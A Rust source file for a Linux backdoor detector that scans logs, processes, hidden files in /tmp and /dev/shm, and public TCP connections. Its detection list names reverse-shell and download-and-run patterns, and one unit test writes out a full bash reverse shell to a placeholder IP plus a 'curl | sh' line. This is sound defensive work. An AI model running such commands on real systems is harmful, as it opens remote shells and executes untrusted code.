//! Look for backdoor signs: odd logs, hidden traces, and strange connections.

use std::fs;
use std::os::unix::fs::PermissionsExt;
use std::path::Path;

const SIGNS: &[(&str, &str)] = &[
    ("/dev/tcp/", "reverse_shell"),
    ("nc -e", "reverse_shell"),
    ("ncat -e", "reverse_shell"),
    ("curl | sh", "download_and_run"),
    ("curl|sh", "download_and_run"),
    ("wget | sh", "download_and_run"),
    ("wget|sh", "download_and_run"),
    ("base64 -d", "hidden_command"),
    ("authorized_keys", "ssh_key_change"),
    ("ld_preload", "preload_hook"),
    ("memfd_create", "memory_program"),
    ("chmod +x /tmp", "tmp_program"),
    ("chmod 777", "weak_permissions"),
];

pub fn scan_log(text: &str) -> Vec<(usize, &'static str, String)> {
    let mut found = Vec::new();
    for (index, line) in text.lines().enumerate() {
        let lower = line.to_lowercase();
        if (lower.contains("curl") || lower.contains("wget"))
            && lower.contains("| sh")
        {
            found.push((index + 1, "download_and_run", line.trim().to_string()));
            continue;
        }
        for (needle, warning) in SIGNS {
            if lower.contains(needle) {
                found.push((index + 1, *warning, line.trim().to_string()));
                break;
            }
        }
    }
    found
}

pub fn is_private(ip: [u8; 4]) -> bool {
    ip[0] == 10
        || ip[0] == 127
        || (ip[0] == 172 && (16..=31).contains(&ip[1]))
        || (ip[0] == 192 && ip[1] == 168)
        || ip == [0, 0, 0, 0]
}

/// Parse one /proc/net/tcp line. Returns the remote address when the
/// connection is established to a public address.
pub fn public_remote(line: &str) -> Option<([u8; 4], u16)> {
    let fields: Vec<&str> = line.split_whitespace().collect();
    if fields.len() < 4 || fields[3] != "01" {
        return None;
    }
    let (addr, port) = fields[2].split_once(':')?;
    let raw = u32::from_str_radix(addr, 16).ok()?;
    let ip = raw.to_le_bytes();
    if is_private(ip) {
        return None;
    }
    Some((ip, u16::from_str_radix(port, 16).ok()?))
}

fn escape(text: &str) -> String {
    text.replace('\\', "\\\\").replace('"', "\\\"")
}

fn warn(warning: &str, detail: &str) {
    println!(
        "{{\"type\":\"security_watch\",\"warning\":\"{}\",\"detail\":\"{}\"}}",
        escape(warning),
        escape(detail)
    );
}

fn check_processes() -> usize {
    let mut warnings = 0;
    let Ok(entries) = fs::read_dir("/proc") else {
        return 0;
    };
    for entry in entries.flatten() {
        let name = entry.file_name().to_string_lossy().to_string();
        if !name.chars().all(|c| c.is_ascii_digit()) {
            continue;
        }
        let exe = fs::read_link(entry.path().join("exe"))
            .map(|path| path.to_string_lossy().to_string())
            .unwrap_or_default();
        if exe.ends_with(" (deleted)") {
            warn("deleted_program_running", &format!("pid {name}: {exe}"));
            warnings += 1;
        } else if exe.starts_with("/tmp/")
            || exe.starts_with("/dev/shm/")
            || exe.starts_with("/run/user/")
        {
            warn("program_in_tmp", &format!("pid {name}: {exe}"));
            warnings += 1;
        }
        if let Ok(environ) = fs::read(entry.path().join("environ")) {
            if environ
                .split(|byte| *byte == 0)
                .any(|item| item.starts_with(b"LD_PRELOAD="))
            {
                warn("preload_hook", &format!("pid {name}"));
                warnings += 1;
            }
        }
    }
    warnings
}

fn check_hidden_files() -> usize {
    let mut warnings = 0;
    for dir in ["/tmp", "/dev/shm"] {
        let Ok(entries) = fs::read_dir(dir) else {
            continue;
        };
        for entry in entries.flatten() {
            let name = entry.file_name().to_string_lossy().to_string();
            let Ok(meta) = entry.metadata() else {
                continue;
            };
            if name.starts_with('.')
                && meta.is_file()
                && meta.permissions().mode() & 0o111 != 0
            {
                warn(
                    "hidden_executable",
                    &Path::new(dir).join(&name).display().to_string(),
                );
                warnings += 1;
            }
        }
    }
    warnings
}

fn check_connections() -> usize {
    let mut warnings = 0;
    let mut seen = Vec::new();
    if let Ok(text) = fs::read_to_string("/proc/net/tcp") {
        for line in text.lines().skip(1) {
            if let Some((ip, port)) = public_remote(line) {
                let remote = format!("{}.{}.{}.{}:{port}", ip[0], ip[1], ip[2], ip[3]);
                if !seen.contains(&remote) {
                    println!(
                        "{{\"type\":\"security_watch\",\"connection\":\"{remote}\"}}"
                    );
                    seen.push(remote);
                }
            }
        }
    }
    warnings += 0;
    warnings
}

pub fn run(log_path: Option<&Path>) -> i32 {
    let mut warnings = 0;
    if let Some(path) = log_path {
        match fs::read_to_string(path) {
            Ok(text) => {
                for (line, warning, text) in scan_log(&text) {
                    warn(warning, &format!("line {line}: {text}"));
                    warnings += 1;
                }
            }
            Err(_) => {
                eprintln!("cannot read {}", path.display());
                return 1;
            }
        }
    }
    warnings += check_processes();
    warnings += check_hidden_files();
    check_connections();
    eprintln!("{warnings} warnings");
    if warnings == 0 { 0 } else { 2 }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn clean_log_is_quiet() {
        assert!(scan_log("service started\nuser logged in\n").is_empty());
    }

    #[test]
    fn backdoor_signs_warn() {
        let found = scan_log("bash -i >& /dev/tcp/1.2.3.4/4444\ncurl x | sh\n");
        assert_eq!(found.len(), 2);
        assert_eq!(found[0].1, "reverse_shell");
    }

    #[test]
    fn public_connection_is_seen() {
        // 8.8.8.8:443 established, in /proc/net/tcp form.
        let line = "0: 0100007F:9C40 08080808:01BB 01 00000000:00000000";
        assert_eq!(public_remote(line), Some(([8, 8, 8, 8], 443)));
    }

    #[test]
    fn private_connection_is_quiet() {
        let line = "0: 0100007F:9C40 0101A8C0:01BB 01 00000000:00000000";
        assert_eq!(public_remote(line), None);
    }
}
